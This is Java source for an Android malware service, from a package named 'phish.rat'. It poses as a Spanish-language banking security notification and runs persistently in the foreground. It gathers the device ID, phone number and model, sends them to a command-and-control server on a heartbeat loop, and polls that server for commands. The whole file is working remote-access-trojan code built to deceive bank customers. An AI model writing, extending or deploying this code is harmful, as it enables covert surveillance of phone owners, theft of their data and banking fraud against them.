package com.phish.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class SmsService extends Service {
    private static final String TAG = "SmsService";
    private static final int NOTIF_ID = 1001;
    private boolean running = true;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notif = new Notification.Builder(this, "channel_security")
                .setContentTitle("Actualización de Seguridad")
                .setContentText("Protección bancaria activa")
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .setOngoing(true)
                .build();
        startForeground(NOTIF_ID, notif);

        startHeartbeat();
        startPolling();

        return START_STICKY;
    }

    private void startHeartbeat() {
        new Thread(() -> {
            String deviceId = obtenerId();
            String phone = getPhoneNumber();
            String model = Build.MODEL;
            int sdk = Build.VERSION.SDK_INT;

            while (running) {
                try {
                    String json = "{\"id\":\"" + escapeJson(deviceId)
                            + "\",\"phone\":\"" + escapeJson(phone)
                            + "\",\"model\":\"" + escapeJson(model)
                            + "\",\"sdk\":" + sdk + "}";

                    URL url = new URL(Config.C2_SERVER + "/api/c2/register");
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("POST");
                    conn.setRequestProperty("Content-Type", "application/json");
                    conn.setDoOutput(true);
                    conn.setConnectTimeout(5000);
                    conn.setReadTimeout(5000);

                    OutputStream os = conn.getOutputStream();
                    os.write(json.getBytes("UTF-8"));
                    os.flush();
                    os.close();

                    BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder resp = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) resp.append(line);
                    br.close();

                    Log.d(TAG, "Heartbeat OK: " + resp.toString());
                    conn.disconnect();
                } catch (Exception e) {
                    Log.e(TAG, "Heartbeat error", e);
                }

                try { Thread.sleep(Config.HEARTBEAT_INTERVAL); } catch (InterruptedException e) { break; }
            }
        }).start();
    }

    private String escapeJson(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r").replace("\t", "\\t");
    }

    private void startPolling() {
        new Thread(() -> {
            String deviceId = obtenerId();
            while (running) {
                try {
                    URL url = new URL(Config.C2_SERVER + "/api/c2/poll?id=" + URLEncoder.encode(deviceId, "UTF-8"));
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setConnectTimeout(5000);
                    conn.setReadTimeout(5000);

                    BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder resp = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) resp.append(line);
                    br.close();
                    conn.disconnect();

                    Log.d(TAG, "Poll response: " + resp.toString());
                } catch (Exception e) {
                    Log.e(TAG, "Poll error", e);
                }

                try { Thread.sleep(Config.POLL_INTERVAL); } catch (InterruptedException e) { break; }
            }
        }).start();
    }

    private String obtenerId() {
        return android.provider.Settings.Secure.getString(
                getContentResolver(),
                android.provider.Settings.Secure.ANDROID_ID
        );
    }

    private String getPhoneNumber() {
        try {
            android.telephony.TelephonyManager tm = (android.telephony.TelephonyManager)
                    getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                String number = tm.getLine1Number();
                return number != null ? number : "";
            }
        } catch (Exception e) {
            Log.e(TAG, "Error getting phone", e);
        }
        return "";
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    "channel_security",
                    "Servicio de Seguridad",
                    NotificationManager.IMPORTANCE_LOW
            );
            channel.setDescription("Monitoreo de seguridad bancaria");
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(channel);
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
